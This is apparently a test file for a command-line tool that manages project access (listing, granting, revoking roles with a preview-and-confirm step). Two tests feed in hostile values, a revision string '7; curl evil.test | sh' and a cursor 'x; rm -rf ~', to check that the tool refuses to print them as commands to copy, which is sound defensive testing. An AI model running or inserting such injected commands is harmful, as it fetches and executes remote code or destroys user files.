import { describe, expect, test } from "bun:test";
import { listLines } from "../src/commands/access.js";
import {
	confirmed,
	env,
	isCommandUrl,
	olderPeer,
	OWNER_TOKEN,
	run,
	testServer,
} from "./harness.js";

describe("access list empty pages", () => {
	const entry = { resource: { type: "project", id: "project_9" } };

	test("an empty first page with a continuation is not the global none", () => {
		expect(
			listLines(
				{ resources: [], nextCursor: "cursor-1", exhausted: false },
				"project",
				"read",
				true,
			),
		).toEqual(["No matches on this page.", "More: --cursor='cursor-1'"]);
		// The continuation it names can still hold a later match.
		expect(listLines({ resources: [entry], exhausted: true }, "project", "read", false)).toEqual([
			"project:project_9",
		]);
	});

	test("access list follows a continuation and scopes empty output to the requested page", async () => {
		const args = ["access", "list", "--type", "project", "--action", "read"];
		const fetch = async (_url: string, init: RequestInit) => {
			const { cursor } = JSON.parse(String(init.body));
			if (cursor === "later") return Response.json({ resources: [entry], exhausted: true });
			if (cursor === "end") return Response.json({ resources: [], exhausted: true });
			return Response.json({ resources: [], nextCursor: "later", exhausted: false });
		};
		const first = await run(args, { env: env(), fetch });
		expect(first.code).toBe(0);
		expect(first.stdout.trim()).toBe("No matches on this page.\nMore: --cursor='later'");
		const later = await run([...args, "--cursor", "later"], { env: env(), fetch });
		expect(later.stdout.trim()).toBe("project:project_9");
		const last = await run([...args, "--cursor", "end"], { env: env(), fetch });
		expect(last.stdout.trim()).toBe("No matches on this page.");
		expect(last.code).toBe(0);
		expect(later.code).toBe(0);
		for (const [flags, page] of [
			[[], { resources: [], nextCursor: "later", exhausted: false }],
			[["--cursor", "end"], { resources: [], exhausted: true }],
		] as const) {
			const json = await run([...args, ...flags, "--json"], { env: env(), fetch });
			expect(json.code).toBe(0);
			expect(JSON.parse(json.stdout)).toEqual(page);
		}
	});

	test("an exhausted empty first page keeps the global message", () => {
		expect(listLines({ resources: [], exhausted: true }, "project", "read", true)).toEqual([
			"No project the configured identity can read.",
		]);
	});

	test("an empty final page requested with a cursor is page-local", () => {
		expect(listLines({ resources: [], exhausted: true }, "project", "read", false)).toEqual([
			"No matches on this page.",
		]);
		expect(
			listLines(
				{ resources: [], nextCursor: "cursor-2", exhausted: false },
				"project",
				"read",
				false,
			),
		).toEqual(["No matches on this page.", "More: --cursor='cursor-2'"]);
	});

	test("nonempty output is unchanged", () => {
		expect(
			listLines(
				{ resources: [entry], nextCursor: "cursor-3", exhausted: false },
				"project",
				"read",
				true,
			),
		).toEqual(["project:project_9", "More: --cursor='cursor-3'"]);
	});
});

describe("access reads", () => {
	test("check answers allowed and denied with exit 0 and 1", async () => {
		const server = testServer();
		const allowed = await run(
			["access", "check", "--resource", "project:project_1", "--action", "read"],
			{ env: env(), fetch: server.fetch },
		);
		expect(allowed).toMatchObject({ code: 0 });
		expect(allowed.stdout).toContain("ALLOWED  read on project:project_1");
		const denied = await run(
			["access", "check", "--resource", "project:project_1", "--action", "read", "--json"],
			{
				env: env("outsider-token"),
				fetch: server.fetch,
			},
		);
		expect(denied.code).toBe(1);
		expect(JSON.parse(denied.stdout)).toEqual({ allowed: false, code: "NOT_FOUND_OR_DENIED" });
	});

	test("permissions lists every action of the configured identity", async () => {
		const server = testServer();
		const result = await run(["access", "permissions", "--resource", "project:project_1"], {
			env: env("viewer-token"),
			fetch: server.fetch,
		});
		expect(result.code).toBe(0);
		expect(result.stdout).toContain("✓ read");
		expect(result.stdout).toContain("✗ manage_members");
		const json = await run(["access", "permissions", "--resource", "project:project_1", "--json"], {
			env: env("viewer-token"),
			fetch: server.fetch,
		});
		expect(JSON.parse(json.stdout).permissions.allowed).toMatchObject({
			read: true,
			manage_members: false,
		});
		const hidden = await run(["access", "permissions", "--resource", "project:nope"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(hidden.code).toBe(1);
		expect(hidden.stdout).toContain("NOT_FOUND_OR_DENIED");
	});

	test("describe shows the owner, members and invitations", async () => {
		const server = testServer();
		const result = await run(["access", "describe", "--resource", "project:project_1"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(result.code).toBe(0);
		expect(result.stdout).toContain("Owner: user:owner");
		expect(result.stdout).toContain("user:editor  editor until 2025-02-01T00:00:00.000Z");
		expect(result.stdout).toContain("user:viewer  viewer");
		const json = JSON.parse(
			(
				await run(["access", "describe", "--resource", "project:project_1", "--json"], {
					env: env(),
					fetch: server.fetch,
				})
			).stdout,
		);
		expect(json.access.members).toHaveLength(2);
		expect(typeof json.access.owner.createdAt).toBe("string");
		const empty = await run(["access", "describe", "--resource", "project:project_2"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(empty.stdout).toContain("Members: none");
		const denied = await run(["access", "describe", "--resource", "project:project_1"], {
			env: env("outsider-token"),
			fetch: server.fetch,
		});
		expect(denied.code).toBe(1);
		expect(denied.stdout).toContain("NOT_FOUND_OR_DENIED");
	});

	test("describe lists pending invitations", async () => {
		const server = testServer();
		const t = server.fixture.sharing.forTenant(
			server.fixture.context({ type: "user", id: "owner" }),
		);
		await t.execute({
			kind: "issueInvitation",
			resource: { type: "project", id: "project_2" },
			recipient: { type: "email", email: "invitee@example.test" },
			role: "viewer",
			expiresAt: new Date("2025-01-10T00:00:00.000Z"),
			idempotencyKey: "inv-1",
		});
		await t.execute({
			kind: "issueInvitation",
			resource: { type: "project", id: "project_2" },
			recipient: { type: "subject", subject: { type: "user", id: "viewer" } },
			role: "editor",
			expiresAt: new Date("2025-01-10T00:00:00.000Z"),
			idempotencyKey: "inv-2",
		});
		const result = await run(["access", "describe", "--resource", "project:project_2"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(result.stdout).toContain("Pending invitations:");
		expect(result.stdout).toContain("invitee@example.test  viewer");
		expect(result.stdout).toContain("user:viewer  editor");
	});

	test("list pages through accessible items", async () => {
		const server = testServer();
		const first = await run(
			["access", "list", "--type", "project", "--action", "read", "--limit", "1"],
			{ env: env(), fetch: server.fetch },
		);
		expect(first.code).toBe(0);
		expect(first.stdout).toContain("project:project_1");
		const cursor = /--cursor='([^']+)'/.exec(first.stdout)?.[1] as string;
		expect(cursor).toBeDefined();
		const second = await run(
			[
				"access",
				"list",
				"--type",
				"project",
				"--action",
				"read",
				"--limit",
				"1",
				"--cursor",
				cursor,
				"--json",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(JSON.parse(second.stdout).resources).toEqual([
			{ resource: { type: "project", id: "project_2" } },
		]);
		const none = await run(["access", "list", "--type", "project", "--action", "read"], {
			env: env("outsider-token"),
			fetch: server.fetch,
		});
		expect(none.stdout).toContain("No project the configured identity can read.");
		const unknown = await run(["access", "list", "--type", "folder", "--action", "read"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(unknown.code).toBe(2);
		expect(unknown.stderr).toContain("UNKNOWN_RESOURCE_TYPE");
	});

	test("history reads recorded changes", async () => {
		const server = testServer();
		await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		const result = await run(
			["access", "history", "--resource", "project:project_2", "--limit", "10"],
			{ env: env(), fetch: server.fetch },
		);
		expect(result.code).toBe(0);
		expect(result.stdout).toMatch(/user:owner {2}\S*grant\S* user:viewer/i);
		const json = JSON.parse(
			(
				await run(["access", "history", "--resource", "project:project_2", "--json"], {
					env: env(),
					fetch: server.fetch,
				})
			).stdout,
		);
		expect(json.ok).toBe(true);
		const empty = await run(["access", "history", "--resource", "project:project_1"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(empty.code).toBe(0);
		const denied = await run(["access", "history", "--resource", "project:project_1"], {
			env: env("outsider-token"),
			fetch: server.fetch,
		});
		expect(denied.code).toBe(1);
		expect(denied.stdout).toContain("NOT_FOUND_OR_DENIED");
		const badCursor = await run(
			["access", "history", "--resource", "project:project_1", "--cursor", "nope"],
			{ env: env(), fetch: server.fetch },
		);
		expect(badCursor.code).toBe(2);
		expect(badCursor.stderr).toContain("INVALID_CURSOR");
	});

	test("history shows a next-page hint", async () => {
		const server = testServer();
		for (const id of ["viewer", "invitee"]) {
			await confirmed(
				[
					"access",
					"grant",
					"--resource",
					"project:project_2",
					"--subject",
					`user:${id}`,
					"--role",
					"viewer",
				],
				{
					env: env(),
					fetch: server.fetch,
				},
			);
		}
		const result = await run(
			["access", "history", "--resource", "project:project_2", "--limit", "1"],
			{ env: env(), fetch: server.fetch },
		);
		expect(result.stdout).toContain("More: --cursor='");
	});
});

describe("access changes", () => {
	test("a change without --confirm previews and changes nothing", async () => {
		const server = testServer();
		const before = server.fixture.adapter;
		const result = await run(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"editor",
				"--until",
				"2025-03-01",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(result.code).toBe(0);
		expect(result.stdout).toContain(
			"Grant user:viewer on project:project_2: no membership → editor until 2025-03-01T00:00:00.000Z",
		);
		expect(result.stdout).toContain("Nothing was changed");
		expect(server.requests.map((request) => request.url.split("/").pop())).toEqual([
			"sharing.describeAccessDetails",
		]);
		const after = await run(["access", "describe", "--resource", "project:project_2", "--json"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(JSON.parse(after.stdout).access.members).toEqual([]);
		expect(before).toBe(server.fixture.adapter);
	});

	test("grant, change and revoke with --confirm apply through the server", async () => {
		const server = testServer();
		const grant = await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
				"--json",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(grant.code).toBe(0);
		expect(JSON.parse(grant.stdout)).toMatchObject({
			applied: true,
			outcome: { applied: true, code: "APPLIED" },
		});
		const change = await confirmed(
			[
				"access",
				"change",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"editor",
				"--until",
				"2025-01-20T12:00:00Z",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(change.code).toBe(0);
		expect(change.stdout).toContain("viewer (permanent) → editor until 2025-01-20T12:00:00.000Z");
		expect(change.stdout).toContain("Applied. New sharing revision");
		const permanent = await run(
			[
				"access",
				"change",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"editor",
				"--permanent",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(permanent.stdout).toContain(
			"editor until 2025-01-20T12:00:00.000Z → editor (permanent)",
		);
		const keep = await run(
			[
				"access",
				"change",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(keep.stdout).toContain("→ viewer until 2025-01-20T12:00:00.000Z");
		const revoke = await confirmed(
			["access", "revoke", "--resource", "project:project_2", "--subject", "user:viewer"],
			{ env: env(), fetch: server.fetch },
		);
		expect(revoke.code).toBe(0);
		expect(revoke.stdout).toContain("→ no membership");
		const described = await run(
			["access", "describe", "--resource", "project:project_2", "--json"],
			{ env: env(), fetch: server.fetch },
		);
		expect(JSON.parse(described.stdout).access.members).toEqual([]);
	});

	test("the preview warns about changes that do nothing", async () => {
		const server = testServer();
		const again = await run(
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			{ env: env(), fetch: server.fetch },
		);
		expect(again.stdout).toContain("Warning: user:viewer is already a member");
		const missing = await run(
			["access", "revoke", "--resource", "project:project_1", "--subject", "user:invitee"],
			{ env: env(), fetch: server.fetch },
		);
		expect(missing.stdout).toContain("nothing to revoke");
		const notMember = await run(
			[
				"access",
				"change",
				"--resource",
				"project:project_1",
				"--subject",
				"user:invitee",
				"--role",
				"viewer",
			],
			{ env: env(), fetch: server.fetch },
		);
		expect(notMember.stdout).toContain("nothing to change");
		const owner = await run(
			["access", "revoke", "--resource", "project:project_1", "--subject", "user:owner"],
			{ env: env(), fetch: server.fetch },
		);
		expect(owner.stdout).toContain("owns project:project_1");
	});

	test("a change the server refuses is reported and exits 1", async () => {
		const server = testServer();
		const result = await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:outsider",
				"--role",
				"viewer",
			],
			{
				env: env(),
				fetch: server.fetch,
			},
		);
		expect(result.code).toBe(1);
		expect(result.stdout).toContain("Not applied: ");
	});

	test("an identity that cannot read the item gets no preview", async () => {
		const server = testServer();
		const result = await run(
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:invitee",
				"--role",
				"viewer",
			],
			{
				env: env("outsider-token"),
				fetch: server.fetch,
			},
		);
		expect(result.code).toBe(1);
		expect(result.stderr).toContain("cannot read its access");
	});

	test("a viewer, who may not read the member list, gets no preview and changes nothing", async () => {
		const server = testServer();
		const result = await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:invitee",
				"--role",
				"viewer",
				"--json",
			],
			{
				env: env("viewer-token"),
				fetch: server.fetch,
			},
		);
		expect(result.code).toBe(1);
		expect(result.stdout).toBe("");
		expect(server.requests.some((request) => isCommandUrl(request.url))).toBe(false);
	});

	// Someone else changes the item after the person read the preview: before the confirmed run reads
	// it (refused locally, nothing sent), or after that read, just before the write (refused by the
	// server against the confirmed revision, nothing applied).
	for (const [moment, message, sent] of [
		["the confirmed run's read", "changed since the preview you confirmed", 0],
		["the write", "changed after the preview", 1],
	] as const) {
		test(`access changed before ${moment} of a confirmed change is refused`, async () => {
			const server = testServer();
			let describes = 0;
			const race = () =>
				server.fixture.sharing
					.forTenant(server.fixture.context({ type: "user", id: "owner" }))
					.execute({
						kind: "grantRole",
						resource: { type: "project", id: "project_2" },
						subject: { type: "user", id: "editor" },
						role: "editor",
						idempotencyKey: "race",
					});
			const racing = async (input: string, init: RequestInit) => {
				if (input.endsWith("sharing.describeAccessDetails")) {
					describes += 1;
					if (sent === 0 && describes === 2) await race();
				}
				if (sent === 1 && isCommandUrl(input)) await race();
				return server.fetch(input, init);
			};
			const argv = [
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			];
			const result = await confirmed(argv, { env: env(), fetch: racing });
			expect(result.code).toBe(1);
			expect(result.stderr).toContain(message);
			expect(result.stderr).toContain("Nothing was changed");
			expect(server.requests.filter((request) => isCommandUrl(request.url))).toHaveLength(sent);
			const access = await server.fixture.sharing
				.forTenant(server.fixture.context({ type: "user", id: "owner" }))
				.describeAccess({ resource: { type: "project", id: "project_2" } });
			expect(
				access.ok && access.access.members.some((member) => member.subject.id === "viewer"),
			).toBe(false);
		});
	}

	test("a confirmed change against an older server is refused, and nothing is applied", async () => {
		const server = testServer();
		const peer = olderPeer(server.fetch);
		const result = await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			{ env: env(), fetch: peer.fetch },
		);
		expect(result.code).toBe(1);
		expect(result.stderr).toContain("cannot apply a change only at the previewed revision");
		expect(peer.sent).toEqual(["sharing.executeIfUnchanged"]);
		// An older Better Auth plugin has no route at all: its own 404 body is refused the same way.
		const routerless = await confirmed(
			[
				"access",
				"grant",
				"--resource",
				"project:project_2",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			{
				env: env(),
				fetch: async (input, init) =>
					input.endsWith("/sharing.executeIfUnchanged")
						? new Response(null, { status: 404 })
						: server.fetch(input, init),
			},
		);
		expect(routerless.code).toBe(1);
		expect(routerless.stderr).toContain("cannot apply a change only at the previewed revision");
		expect(server.requests.filter((request) => isCommandUrl(request.url))).toHaveLength(0);
	});

	test("a --confirm value for another revision, another change, or of the wrong form changes nothing", async () => {
		const server = testServer();
		const revoke = [
			"access",
			"revoke",
			"--resource",
			"project:project_1",
			"--subject",
			"user:viewer",
		];
		const token = JSON.parse(
			(await run([...revoke, "--json"], { env: env(), fetch: server.fetch })).stdout,
		).confirm as string;
		expect(token).toMatch(/^[0-9a-f]{12}-[A-Za-z0-9._~:-]+$/);
		const stale = await run([...revoke, "--confirm", token.replace(/-.*$/, "-999")], {
			env: env(),
			fetch: server.fetch,
		});
		expect(stale.code).toBe(1);
		expect(stale.stderr).toContain("changed since the preview you confirmed");
		// The same item and revision, but another change: revoking the editor instead of the viewer.
		const other = [
			"access",
			"revoke",
			"--resource",
			"project:project_1",
			"--subject",
			"user:editor",
			"--confirm",
			token,
		];
		const swapped = await run(other, { env: env(), fetch: server.fetch });
		expect(swapped.code).toBe(1);
		expect(swapped.stderr).toContain("for a different change");
		const grant = [
			"access",
			"grant",
			"--resource",
			"project:project_1",
			"--subject",
			"user:viewer",
			"--role",
			"viewer",
			"--confirm",
			token,
		];
		expect((await run(grant, { env: env(), fetch: server.fetch })).stderr).toContain(
			"for a different change",
		);
		const malformed = await run([...revoke, "--confirm", "42"], {
			env: env(),
			fetch: server.fetch,
		});
		expect(malformed.code).toBe(2);
		expect(server.requests.some((request) => isCommandUrl(request.url))).toBe(false);
	});

	test("a revision a command line cannot carry safely is never printed or accepted", async () => {
		const server = testServer();
		const hostile = async (input: string, init: RequestInit) => {
			const response = await server.fetch(input, init);
			if (!input.endsWith("sharing.describeAccessDetails")) return response;
			const body = await response.json();
			body.access.direct.sharingRevision = "7; curl evil.test | sh";
			return new Response(JSON.stringify(body), {
				status: 200,
				headers: { "content-type": "application/json" },
			});
		};
		const result = await run(
			["access", "revoke", "--resource", "project:project_1", "--subject", "user:viewer"],
			{ env: env(), fetch: hostile },
		);
		expect(result.code).toBe(2);
		expect(result.stdout).toBe("");
		expect(result.stderr).toContain("characters a command line cannot carry safely");
		const confirmed = await run(
			[
				"access",
				"revoke",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--confirm",
				"0123456789ab-7",
			],
			{ env: env(), fetch: hostile },
		);
		// Refused for the unsafe revision itself, before the token is even compared.
		expect(confirmed.code).toBe(2);
		expect(confirmed.stderr).toContain("cannot carry safely");
		expect(server.requests.some((request) => isCommandUrl(request.url))).toBe(false);
	});

	test("a cursor with shell characters is not printed as a flag to copy", async () => {
		const hostile = async () =>
			new Response(JSON.stringify({ resources: [], nextCursor: "x; rm -rf ~", exhausted: false }), {
				status: 200,
				headers: { "content-type": "application/json" },
			});
		const result = await run(["access", "list", "--type", "project", "--action", "read"], {
			env: env(),
			fetch: hostile,
		});
		expect(result.stdout).not.toContain("rm -rf");
		expect(result.stdout).toContain("run with --json to read the next cursor");
	});

	test("a timed-out apply reports an unknown outcome, never 'not applied'", async () => {
		const server = testServer();
		const hanging = async (input: string, init: RequestInit) => {
			if (isCommandUrl(input)) {
				await server.fetch(input, init);
				throw new TypeError("socket hang up");
			}
			return server.fetch(input, init);
		};
		const argv = [
			"access",
			"grant",
			"--resource",
			"project:project_2",
			"--subject",
			"user:viewer",
			"--role",
			"viewer",
		];
		const result = await confirmed(argv, { env: env(), fetch: hanging });
		expect(result.code).toBe(2);
		expect(result.stderr).toContain("may or may not have been applied");
		expect(result.stdout).not.toContain("Not applied");
	});

	test("bad change arguments are usage errors", async () => {
		const server = testServer();
		const cases = [
			[
				"access",
				"revoke",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
			],
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
				"--permanent",
			],
			[
				"access",
				"change",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
				"--permanent",
				"--until",
				"2026-01-01",
			],
			["access", "grant", "--resource", "project:project_1", "--subject", "user:viewer"],
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
				"--until",
				"2026-02-30",
			],
			[
				"access",
				"grant",
				"--resource",
				"project:project_1",
				"--subject",
				"user:viewer",
				"--role",
				"viewer",
				"--until",
				"tomorrow",
			],
			["access", "list", "--type", "project", "--action", "read", "--limit", "500"],
			["access", "list", "--type", "project", "--action", "read", "--limit", "ten"],
			["access", "describe", "--resource", "project"],
			["access", "describe", "--resource", "project:x", "extra"],
			["access"],
			["access", "frobnicate"],
		];
		for (const argv of cases) {
			const result = await run(argv, { env: env(), fetch: server.fetch });
			expect({ argv, code: result.code }).toEqual({ argv, code: 2 });
			expect(result.stderr).toContain("Run rolebook --help");
		}
		expect(server.requests).toEqual([]);
	});

	test("the token never appears in any output", async () => {
		const server = testServer();
		const outputs = [
			await run(["access", "describe", "--resource", "project:project_1"], {
				env: env(),
				fetch: server.fetch,
			}),
			await confirmed(
				[
					"access",
					"grant",
					"--resource",
					"project:project_2",
					"--subject",
					"user:viewer",
					"--role",
					"viewer",
					"--json",
				],
				{ env: env(), fetch: server.fetch },
			),
			await run(["access", "describe", "--resource", "project:project_1"], {
				env: env(),
				fetch: () => Promise.reject(new TypeError(`connect failed ${OWNER_TOKEN}`)),
			}),
		];
		for (const output of outputs) expect(output.stdout + output.stderr).not.toContain(OWNER_TOKEN);
		expect(outputs[2]?.stderr).toContain("Could not reach the Rolebook server");
	});
});
